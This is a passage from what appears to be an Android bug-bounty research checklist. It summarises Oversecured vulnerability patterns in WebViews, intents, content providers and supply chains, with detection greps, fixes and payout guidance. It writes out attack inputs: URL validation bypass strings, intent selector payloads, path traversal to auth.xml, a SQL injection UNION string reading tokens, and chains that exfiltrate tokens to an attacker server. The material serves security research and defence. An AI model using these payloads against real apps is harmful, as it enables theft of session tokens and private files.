**Uri.getLastPathSegment() trap:** this API URL-decodes before splitting. So
`content://x/..%2f..%2fshared_prefs%2fauth.xml` has last segment `../../shared_prefs/auth.xml`.
Apps that use it for "safe" filename extraction are vulnerable.

## Oversecured research patterns (from 19 blog posts)

### OS-01: URL validation bypass compendium (WebView checklist + deep links)
Beyond `endsWith`/`startsWith`, Oversecured documents these bypass techniques:
- **Scheme bypass:** `javascript://legitimate.com/%0aalert(1)` passes host check, executes JS
- **File scheme:** `file://legitimate.com/sdcard/exploit.html` passes host check, reads local files
- **Content scheme:** `content://legitimate.com/` passes host check, reads content providers
- **HierarchicalUri reflection** (pre-API 28): build `Uri$HierarchicalUri` via reflection where
  `getHost()` returns `legitimate.com` but `toString()` returns `https://legitimate.com@attacker.com`.
  Needs co-installed app. `RestrictionBypass` tool circumvents API 28 restrictions.
- **Backslash parsing** (API 1–24): `https://attacker.com\\@legitimate.com` — `Uri.parse` and
  `java.net.URL` return `legitimate.com` as host, but WebView loads attacker's site.
  Fix: validate with `java.net.URI` (throws on backslashes) or require minSdk 25+.
- **Intent selector bypass:** `intent://open#Intent;scheme=myapp;component=pkg/.Internal;SEL;action=VIEW;end`
  — filter matches on VIEW, but selector launches InternalActivity. Chrome blocks selectors;
  most WebViews and Firefox do NOT.

### OS-02: WebResourceResponse file theft (Amazon Shopping case)
A WebView's `shouldInterceptRequest` maps URL path prefixes to local files. The filename comes
from `uri.getLastPathSegment()` which decodes `%2F` → traversal.
**Chain:** exported activity loads attacker URL in WebView → JS XHR to
`https://app.local/files/..%2f..%2fshared_prefs%2fDataStore.xml` → `shouldInterceptRequest`
serves the file → JS exfils to attacker server. Amazon Shopping: session token stolen this way.
**Detection grep:** `shouldInterceptRequest`, `WebResourceResponse`, `FileInputStream` near
`getLastPathSegment()` or URL-derived path. Fix: use `WebViewAssetLoader`.

### OS-03: File chooser theft via WebView (unfixed at OS level)
`onShowFileChooser()` creates an implicit intent via `fileChooserParams.createIntent()`.
Malicious app registers for `GET_CONTENT` with high priority, returns `file:///data/user/0/com.victim/databases/tokens.db`.
The WebView delivers the file content to the page. Google classified this as a **developer error**
(not an OS bug), so it remains unfixed at the system level.
**Detection grep:** `onShowFileChooser`, `createIntent()`, `onReceiveValue` without URI validation.

### OS-04: Cookie installation attack
`CookieManager.setCookie(url, "token=...")` where `url` is attacker-influenced.
WebViews in one app share cookie storage. If the app installs an auth cookie for
`https://attacker.com`, any later WebView load to that domain receives the token.
**Detection grep:** `CookieManager`, `setCookie(` with external/intent-derived URL parameter.

### OS-05: loadDataWithBaseURL UXSS (Evernote — 6 findings)
`webView.loadDataWithBaseURL("https://google.com/", "<script>...</script>", null, null, null)`
executes attacker JS in google.com's origin. Evernote's `GnomeWebViewActivity` passed
attacker-controlled HTML and base URL to this method, enabling:
- Universal XSS (script in any origin)
- Cookie theft from all sites
- File rewrite via JS bridge
- Microphone activation
Also: **Activity reuse attack** — exported WebView loads trusted domain first, then
`onNewIntent` receives `javascript:` URL → script runs in the trusted domain's origin.
**Detection grep:** `loadDataWithBaseURL(` where baseUrl or data comes from intent extras.

### OS-06: createPackageContext code execution (1 in 50 apps)
App discovers "modules" by scanning installed packages matching a prefix:
```java
if (pkg.startsWith("com.victim.module.")) {
    Context ctx = createPackageContext(pkg, CONTEXT_INCLUDE_CODE | CONTEXT_IGNORE_SECURITY);
    ctx.getClassLoader().loadClass("com.victim.MainInterface").getMethod("getInterface").invoke(null);
}
```
Attacker publishes `com.victim.module.evil` on Play Store. Code runs in victim's process with
victim's permissions. **No signature check = game over.**
**Detection grep:** `createPackageContext`, `CONTEXT_INCLUDE_CODE`, `getInstalledPackages` +
`loadClass` or `getClassLoader`.

### OS-07: Play Core Library code execution (CVE-2020-8913)
Unprotected broadcast receiver in Google Play Core Library accepted file-carrying intents.
Path traversal via `split_id` extra placed a `config.*`-prefixed file in `verified-splits/`.
That file loaded into the ClassLoader on next launch → persistent code execution.
**Detection:** check Play Core Library version. Fixed in 1.7.2+. Many apps ship old versions.
`grep -r "play-core\|play.core" decompiled/ | grep version`

### OS-08: System.load from writable paths (TikTok + Samsung)
App checks `File.exists()` for native libraries at predictable private paths, then calls
`System.load()`. Attacker writes malicious `.so` to that path (via arbitrary file write from
another bug), and the app loads it on every subsequent launch — **persistent code execution**.
TikTok: referenced unused libraries at known paths. Samsung: copied .so from external storage.
**Detection grep:** `System.load(` with path not in `lib/` or `nativeLibraryDir`.

### OS-09: Implicit intent result interception (Samsung CVE-2021-25388)
`startActivityForResult` with `ACTION_PICK` / `IMAGE_CAPTURE` / `ACTION_GET_CONTENT`.
Malicious app registers higher-priority filter, returns `file://` URI to victim's private files.
Victim copies the result to external storage → file theft.
**Detection grep:** `startActivityForResult` + implicit action + `onActivityResult` that copies
to external storage without validating the returned URI.

### OS-10: Content provider shared-database SQLi
Two providers with different permission levels share the same `SQLiteOpenHelper` database.
The less-protected provider's `query()` passes `selection` directly to SQL.
`selection = "1=1) UNION SELECT token,1,1,1 FROM auth_table--"` reads the protected table.
**Detection:** multiple `ContentProvider` classes using the same DB helper.

### OS-11: NanoHTTPD local web server file theft
App embeds an HTTP server (NanoHTTPD) on a local port to serve cached content.
Path traversal in the request path: `GET /../../shared_prefs/auth.xml HTTP/1.1`.
Reachable from any app or web page on the same device.
**Detection grep:** `NanoHTTPD`, `SimpleWebServer`, `HttpServer` + file serving without path validation.

### OS-12: Content provider proxy escalation
Provider A (normal permission) proxies requests to Provider B (dangerous permission, e.g. contacts).
Any app that obtains the normal permission reads contacts through the proxy.
Also: dynamic proxy where the target URI comes from a query parameter → access to ALL providers.
**Detection grep:** `ContentResolver.query(` inside a `ContentProvider.query()` implementation
where the URI comes from the incoming request's parameters.

### OS-13: grantUriPermissions prefix escalation
`FLAG_GRANT_PREFIX_URI_PERMISSION` on a root authority grants access to ALL paths under that
provider, not just the intended one. Combined with intent redirection, this exposes the entire
FileProvider tree.
**Detection grep:** `FLAG_GRANT_PREFIX_URI_PERMISSION`, `grantUriPermissions="true"` + broad
`file_paths.xml` entries.

### OS-14: Vendor-modified AOSP security check bypass (Samsung)
Samsung's `Managed Provisioning` skipped AOSP's `verifyActionAndCaller` check when a
`requestId` extra was positive. Attacker controlled that extra → install any APK with
Device Admin + remove other apps. **Lesson:** always diff vendor forks against upstream AOSP
for removed or weakened security checks.

### OS-15: SharedUserId chaining (Samsung CVE-2021-25393)
Two apps with `android:sharedUserId="android.uid.system"` share a sandbox. One has an insecure
FileProvider → chain through the shared UID to reach system files. Always check `sharedUserId`
declarations alongside FileProvider paths.

### OS-16: MavenGate supply chain (for static analysis)
14.18% of Maven Central groupIds have abandoned domains that can be purchased. Attacker buys
domain → adds DNS TXT record → claims groupId → publishes malicious version.
**Detection:** check app's transitive dependencies for abandoned domain registrations.
`./gradlew dependencies | grep -v "android\|google\|jetbrains"` → verify domain ownership.

## What gets paid vs. rejected (Android client)

### Pays well ($1,000+)
- Deep link → token theft to attacker-controlled domain (one-click, $6,337 max)
- Intent redirection → FileProvider file read of auth tokens (co-installed app, $1,000+)
- Arbitrary file write → code execution via lib injection (co-installed app, Critical)
- Exported WebView + no host check → cookie/token theft (co-installed app or one-click)
- Content provider path traversal → auth.xml / database read

### Pays modest ($100–$750)
- CSRF-like action via deep link (follow, logout, link-account) — $2,940 for follow
- File theft without code execution (symlink, exported upload activity) — $500–$750
- Content provider SQLi (usually Low, $150)
- PendingIntent hijack → permission inheritance (usually Low, $250)
- Forced logout DoS via exported activity (Medium)

### Gets rejected (don't report alone)
- Exported component accessible but no data/action exposed
- `android:allowBackup="true"` without proven data theft
- Missing root/emulator/Frida detection (testing prerequisite, not a finding)
- Missing certificate pinning (testing prerequisite)
- Tapjacking without a critical single-tap action AND Android 12+ mitigates
- Task hijacking (StrandHogg) on Android 11+ (mitigated by OS)
- Data readable only with root AND not in backup/SD card
- Clipboard/keyboard cache monitoring (Low, usually informative)
- App-switcher snapshots of sensitive screens
- Missing obfuscation / ProGuard
- `debuggable=true` without demonstrated exploit chain

### Google Mobile VRP payout tiers (Google apps only)
- Remote no-interaction RCE in Tier 1 app: up to $30,000
- Remote 1-click data theft in Tier 1: up to $7,500
- Local privilege escalation / file read: up to $2,500
- Certificate pinning bypass alone: NOT accepted
- "App runs on rooted device": NOT accepted
- Hardcoded API key alone (no proven access): informative
- Hardcoded API key + proven unauthorized data access: High

## Kill rules (bug bounty mode)

Auto-drop (unless chained to demonstrated impact):
- Exported component with no data/action exposure (AND-CL-01 negative)
- Task hijacking on Android 11+ (AND-CL-18)
- Tapjacking without a critical one-tap action (AND-CL-17)
- Clipboard/keyboard cache (AND-CL-29/30)
- Memory retention (AND-CL-31)
- App-switcher snapshots (AND-CL-19)
- Data readable only with root (AND-CL-22..25 when not in backup/SD card)
